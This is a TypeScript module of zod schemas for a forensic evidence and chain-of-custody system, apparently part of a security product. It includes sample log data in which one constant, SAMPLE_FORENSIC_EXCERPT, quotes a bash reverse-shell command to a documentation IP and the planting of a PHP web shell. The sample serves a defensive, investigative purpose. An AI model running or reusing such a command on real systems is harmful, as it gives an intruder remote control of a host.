import { z } from 'zod';
import { SIEM_PROVENANCE_VALUES, SIEM_SEVERITY_VALUES } from './siemSchema.ts';

// ============================================================================
// GovShield AI — Phase 5: AI Forensic Studio & Evidence Custody Contracts
// Enforces immutable SHA-256 evidence manifests, chained custody logs,
// evidence-cited AI synthesis (facts vs hypotheses), independent human sign-off,
// and verifiable court-ready export dossiers.
// ============================================================================

export const FORENSIC_CASE_STATUS_VALUES = [
  'OPEN',
  'COLLECTING',
  'ANALYZING',
  'PENDING_SIGNOFF',
  'SIGNED_OFF',
  'SEALED',
  'ARCHIVED',
] as const;
export type ForensicCaseStatus = (typeof FORENSIC_CASE_STATUS_VALUES)[number];

export const FORENSIC_CLASSIFICATION_VALUES = [
  'PUBLIC',
  'OFFICIAL',
  'CONFIDENTIAL',
  'RESTRICTED',
  'SECRET',
] as const;
export type ForensicClassificationTier = (typeof FORENSIC_CLASSIFICATION_VALUES)[number];

export const EVIDENCE_ARTIFACT_TYPES = [
  'MEMORY_DUMP',
  'DISK_IMAGE',
  'PCAP_CAPTURE',
  'LOG_BUNDLE',
  'PROCESS_TIMELINE',
  'MALWARE_SAMPLE',
  'CONFIG_SNAPSHOT',
  'AUDIT_EXPORT',
] as const;
export type EvidenceArtifactType = (typeof EVIDENCE_ARTIFACT_TYPES)[number];

export const CUSTODY_ACTION_VALUES = [
  'COLLECTED',
  'HASH_VERIFIED',
  'TRANSFERRED',
  'ANALYZED',
  'ACCESSED',
  'EXPORTED',
  'SEALED',
] as const;
export type CustodyActionType = (typeof CUSTODY_ACTION_VALUES)[number];

export const HUMAN_SIGNOFF_STATUS_VALUES = [
  'NONE',
  'PENDING',
  'APPROVED',
  'REJECTED',
] as const;
export type HumanSignOffStatus = (typeof HUMAN_SIGNOFF_STATUS_VALUES)[number];

export const CUSTODY_GENESIS_HASH = '0'.repeat(64);

export const ALLOWED_CASE_TRANSITIONS: Record<
  ForensicCaseStatus,
  readonly ForensicCaseStatus[]
> = {
  OPEN: ['COLLECTING', 'ANALYZING', 'ARCHIVED'],
  COLLECTING: ['ANALYZING', 'PENDING_SIGNOFF', 'ARCHIVED'],
  ANALYZING: ['COLLECTING', 'PENDING_SIGNOFF', 'ARCHIVED'],
  PENDING_SIGNOFF: ['SIGNED_OFF', 'ANALYZING', 'ARCHIVED'],
  SIGNED_OFF: ['SEALED', 'ARCHIVED'],
  SEALED: ['ARCHIVED'],
  ARCHIVED: [],
};

export function canTransitionForensicCase(
  from: ForensicCaseStatus,
  to: ForensicCaseStatus,
): boolean {
  return (ALLOWED_CASE_TRANSITIONS[from] ?? []).includes(to);
}

const sha256Schema = z
  .string()
  .regex(/^[0-9a-f]{64}$/, 'Must be a 64-character lowercase SHA-256 hex digest');
const safeIdSchema = z
  .string()
  .trim()
  .min(1)
  .max(128)
  .regex(/^[a-zA-Z0-9_\-]+$/);

// 1. Seal Evidence Manifest Request
export const sealEvidenceRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  evidenceCode: z
    .string()
    .trim()
    .min(3)
    .max(64)
    .regex(/^[a-zA-Z0-9_\-]+$/),
  label: z.string().trim().min(3).max(160),
  artifactType: z.enum(EVIDENCE_ARTIFACT_TYPES),
  storageRef: z.string().trim().min(5).max(300),
  sizeBytes: z.number().int().min(1).max(100_000_000_000),
  acquisitionMethod: z.string().trim().min(3).max(160),
  sourceHost: z.string().trim().min(2).max(160),
  excerpt: z.string().trim().min(4).max(1500),
  providedContentSha256: sha256Schema.optional(),
  classificationTier: z.enum(FORENSIC_CLASSIFICATION_VALUES).default('OFFICIAL'),
});
export type SealEvidenceRequest = z.infer<typeof sealEvidenceRequestSchema>;

// 2. Chain-of-Custody Entry Hash Request
export const custodyHashRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  evidenceId: safeIdSchema,
  sequence: z.number().int().min(1).max(100_000_000),
  action: z.enum(CUSTODY_ACTION_VALUES),
  actorRole: z.string().trim().min(2).max(64),
  fromCustodian: z.string().trim().min(2).max(120),
  toCustodian: z.string().trim().min(2).max(120),
  locationRef: z.string().trim().min(2).max(160),
  notes: z.string().trim().min(4).max(400),
  prevCustodyHash: sha256Schema,
});
export type CustodyHashRequest = z.infer<typeof custodyHashRequestSchema>;

// 3. Verify Chain-of-Custody Request
export const verifyCustodyEventItemSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  evidenceId: safeIdSchema,
  sequence: z.number().int().min(1).max(100_000_000),
  action: z.enum(CUSTODY_ACTION_VALUES),
  actorUid: safeIdSchema,
  actorRole: z.string().trim().min(2).max(64),
  fromCustodian: z.string().trim().min(2).max(120),
  toCustodian: z.string().trim().min(2).max(120),
  locationRef: z.string().trim().min(2).max(160),
  notes: z.string().trim().min(4).max(400),
  prevCustodyHash: sha256Schema,
  custodyHash: sha256Schema,
});

export const verifyCustodyChainRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  events: z.array(verifyCustodyEventItemSchema).max(500),
});
export type VerifyCustodyChainRequest = z.infer<typeof verifyCustodyChainRequestSchema>;

// 4. Evidence-Cited AI Forensic Synthesis Request
export const citedEvidenceInputSchema = z.object({
  evidenceId: safeIdSchema,
  evidenceCode: z.string().trim().min(2).max(64),
  label: z.string().trim().min(2).max(160),
  artifactType: z.enum(EVIDENCE_ARTIFACT_TYPES),
  contentSha256: sha256Schema,
  sourceHost: z.string().trim().min(2).max(160),
  excerpt: z.string().trim().min(4).max(1500),
});
export type CitedEvidenceInput = z.infer<typeof citedEvidenceInputSchema>;

export const forensicAiSynthesisRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  caseCode: z.string().trim().min(3).max(64),
  caseTitle: z.string().trim().min(3).max(200),
  declaredClassification: z.enum(FORENSIC_CLASSIFICATION_VALUES).default('OFFICIAL'),
  analystFocus: z.string().trim().min(10).max(1500),
  evidenceManifests: z.array(citedEvidenceInputSchema).min(1).max(12),
});
export type ForensicAiSynthesisRequest = z.infer<typeof forensicAiSynthesisRequestSchema>;

// 5. Court-Ready Export Package Request
export const buildExportPackageRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseId: safeIdSchema,
  caseCode: z.string().trim().min(3).max(64),
  titleEn: z.string().trim().min(3).max(200),
  titleBn: z.string().trim().max(200).default(''),
  classificationTier: z.enum(FORENSIC_CLASSIFICATION_VALUES),
  caseStatus: z.enum(FORENSIC_CASE_STATUS_VALUES),
  createdByUid: safeIdSchema,
  signedOffByUid: z.string().trim().max(128),
  signOffNotes: z.string().trim().max(500).default(''),
  custodyChainVerified: z.boolean(),
  custodyRootSha256: sha256Schema,
  evidenceManifests: z.array(
    z.object({
      evidenceId: safeIdSchema,
      evidenceCode: z.string().trim().min(2).max(64),
      label: z.string().trim().min(2).max(160),
      artifactType: z.enum(EVIDENCE_ARTIFACT_TYPES),
      storageRef: z.string().trim().min(5).max(300),
      contentSha256: sha256Schema,
      manifestSha256: sha256Schema,
      collectedBy: safeIdSchema,
    }),
  ).min(1).max(50),
  approvedSynthesis: z
    .object({
      synthesisId: safeIdSchema,
      outputSha256: sha256Schema,
      reviewedBy: safeIdSchema,
      verifiedFacts: z.array(z.string().max(400)).max(12),
      aiHypotheses: z.array(z.string().max(400)).max(12),
      mitreTechniques: z.array(z.string().max(32)).max(10),
    })
    .optional(),
});
export type BuildExportPackageRequest = z.infer<typeof buildExportPackageRequestSchema>;

export const SAMPLE_FORENSIC_EXCERPT =
  '2026-12-12T11:41:52Z host=gw-cbs-prd-01 uid=www-data cmd="/bin/bash -i >& /dev/tcp/198.51.100.44/4444 0>&1" followed by unauthorized write to /var/www/html/uploads/cmd.php (sha256 verified against FIM snapshot).';

export const TIMELINE_SOURCE_TYPES = [
  'CASE_OPENED',
  'EVIDENCE_ACQUISITION',
  'CUSTODY_EVENT',
  'SIEM_ALERT',
  'AI_SYNTHESIS',
  'HUMAN_REVIEW',
  'SIGNOFF_SEAL',
  'INVESTIGATOR_NOTE',
] as const;
export type ForensicTimelineSourceType = (typeof TIMELINE_SOURCE_TYPES)[number];

export const createForensicCaseRequestSchema = z.object({
  tenantId: safeIdSchema,
  caseCode: z
    .string()
    .trim()
    .min(3)
    .max(64)
    .regex(/^[a-zA-Z0-9_\-]+$/),
  titleEn: z.string().trim().min(3).max(200),
  titleBn: z.string().trim().max(200).default(''),
  classificationTier: z.enum(FORENSIC_CLASSIFICATION_VALUES).default('OFFICIAL'),
  severity: z.enum(SIEM_SEVERITY_VALUES).default('HIGH'),
  linkedIncidentId: z.string().trim().max(128).default(''),
  summary: z.string().trim().min(6).max(1500),
  provenance: z.enum(SIEM_PROVENANCE_VALUES).default('REAL'),
});
export type CreateForensicCaseRequest = z.infer<typeof createForensicCaseRequestSchema>;

export const acquireEvidenceArtifactRequestSchema = z.object({
  tenantId: safeIdSchema,
  evidenceCode: z
    .string()
    .trim()
    .min(3)
    .max(64)
    .regex(/^[a-zA-Z0-9_\-]+$/),
  label: z.string().trim().min(3).max(160),
  artifactType: z.enum(EVIDENCE_ARTIFACT_TYPES),
  storageRef: z.string().trim().min(5).max(300).optional(),
  sizeBytes: z.number().int().min(1).max(100_000_000_000).optional(),
  acquisitionMethod: z.string().trim().min(3).max(160),
  sourceHost: z.string().trim().min(2).max(160),
  excerpt: z.string().trim().min(4).max(1500),
  rawArtifactPayload: z.string().max(64000).optional(),
  providedContentSha256: sha256Schema.optional(),
  classificationTier: z.enum(FORENSIC_CLASSIFICATION_VALUES).default('OFFICIAL'),
  custodianLabel: z.string().trim().max(120).optional(),
});
export type AcquireEvidenceArtifactRequest = z.infer<typeof acquireEvidenceArtifactRequestSchema>;

export const appendCustodyEventRequestSchema = z.object({
  tenantId: safeIdSchema,
  evidenceId: safeIdSchema,
  action: z.enum(CUSTODY_ACTION_VALUES),
  fromCustodian: z.string().trim().min(2).max(120),
  toCustodian: z.string().trim().min(2).max(120),
  locationRef: z.string().trim().min(2).max(160),
  notes: z.string().trim().min(4).max(400),
});
export type AppendCustodyEventRequest = z.infer<typeof appendCustodyEventRequestSchema>;

export const reviewSynthesisRequestSchema = z.object({
  tenantId: safeIdSchema,
  decision: z.enum(['APPROVED', 'REJECTED']),
  reviewNotes: z.string().trim().min(4).max(500),
});
export type ReviewSynthesisRequest = z.infer<typeof reviewSynthesisRequestSchema>;

export const submitCaseSignOffRequestSchema = z.object({
  tenantId: safeIdSchema,
});
export type SubmitCaseSignOffRequest = z.infer<typeof submitCaseSignOffRequestSchema>;

export const signOffCaseRequestSchema = z.object({
  tenantId: safeIdSchema,
  decision: z.enum(['APPROVED', 'REJECTED']),
  signOffNotes: z.string().trim().min(6).max(500),
});
export type SignOffCaseRequest = z.infer<typeof signOffCaseRequestSchema>;

export const createTimelineEntryRequestSchema = z.object({
  tenantId: safeIdSchema,
  occurredAtIso: z.string().trim().min(10).max(40),
  sourceType: z.enum(TIMELINE_SOURCE_TYPES).default('INVESTIGATOR_NOTE'),
  summary: z.string().trim().min(4).max(600),
  linkedEvidenceId: safeIdSchema.optional(),
  artifactRef: z.string().trim().max(300).optional(),
});
export type CreateTimelineEntryRequest = z.infer<typeof createTimelineEntryRequestSchema>;

export { SIEM_PROVENANCE_VALUES, SIEM_SEVERITY_VALUES };
